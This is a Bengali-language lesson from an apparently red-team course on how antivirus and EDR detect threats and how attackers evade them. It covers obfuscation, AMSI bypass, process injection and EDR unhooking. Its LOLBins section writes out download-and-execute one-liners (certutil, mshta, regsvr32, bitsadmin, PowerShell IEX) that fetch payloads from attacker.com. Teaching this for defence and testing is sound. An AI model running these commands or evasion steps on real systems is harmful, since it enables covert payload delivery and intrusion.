# ক্লাস ৩৯: Evasion Techniques ও AV/EDR Bypass 🥷

## 📌 এই ক্লাসে যা শিখবেন

- AV ও EDR কিভাবে কাজ করে
- Signature Evasion
- AMSI Bypass
- Living off the Land (LOLBins)
- Process Injection

---

## ১. AV / EDR কিভাবে Detect করে

```
Detection Methods:
├── Signature-based → known malware signature match
├── Heuristic → সন্দেহজনক behavior pattern
├── Behavioral → runtime behavior monitoring
├── Sandboxing → সন্দেহজনক ফাইল sandbox এ চালানো
├── Machine Learning → anomaly detection
├── AMSI → PowerShell/script scanning (Windows)
└── ETW → Event Tracing for Windows

EDR vs AV:
├── AV → মূলত signature-based, file scanning
└── EDR → behavioral + telemetry + response
    ├── Process monitoring
    ├── API hooking
    ├── Memory scanning
    └── Network monitoring
```

---

## ২. Evasion Techniques

### Payload Obfuscation

```
├── String encoding (Base64, XOR, AES)
├── Variable renaming
├── Code splitting
├── Dead code insertion
├── Control flow obfuscation
└── Packing (UPX, custom packers)
```

### AMSI Bypass (Windows PowerShell)

```powershell
# AMSI = Antimalware Scan Interface
# PowerShell, .NET, VBA, JScript scan করে

# Bypass methods (ক্রমাগত পরিবর্তন হয়):
# Memory patching
# Reflection-based
# COM hijacking
```

---

## ৩. Living off the Land (LOLBins)

```
LOLBins = বৈধ Windows binary ব্যবহার করে ম্যালিশাস কাজ

certutil:
certutil -urlcache -split -f http://attacker.com/payload.exe payload.exe

mshta:
mshta http://attacker.com/payload.hta

regsvr32:
regsvr32 /s /n /u /i:http://attacker.com/file.sct scrobj.dll

bitsadmin:
bitsadmin /transfer job http://attacker.com/payload.exe C:\temp\payload.exe

PowerShell:
powershell -ep bypass -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/script.ps1')"

rundll32:
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication"

# LOLBAS Project: lolbas-project.github.io
```

---

## ৪. Process Injection

```
বৈধ process এ ম্যালিশাস কোড inject করা:

Common Techniques:
├── Classic DLL Injection
│   └── OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread
├── Process Hollowing
│   └── বৈধ process suspend → memory replace → resume
├── APC Injection
│   └── Alertable thread এ APC queue
├── Thread Hijacking
│   └── Thread suspend → context change → resume
└── Reflective DLL Injection
    └── Memory-only DLL load (disk touch নেই)
```

---

## ৫. Modern Evasion Tips

```
├── Direct syscalls → ntdll.dll hook bypass
├── Unhooking → EDR hook সরানো
├── ETW patching → Event logging disable
├── Sleep obfuscation → Memory scanning bypass
├── Indirect syscalls → Call stack spoofing
├── Module stomping → Legitimate DLL overwrite
└── Hardware breakpoints → Debugging technique
```

---

## ✅ চেকলিস্ট

- [ ] AV ও EDR detection methods বুঝি
- [ ] Payload obfuscation কনসেপ্ট জানি
- [ ] LOLBins ব্যবহার জানি
- [ ] Process injection বুঝি
- [ ] AMSI bypass কনসেপ্ট জানি

---

[⬅️ আগের ক্লাস](class-38.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৪০ — Red Team Infrastructure](class-40.md)
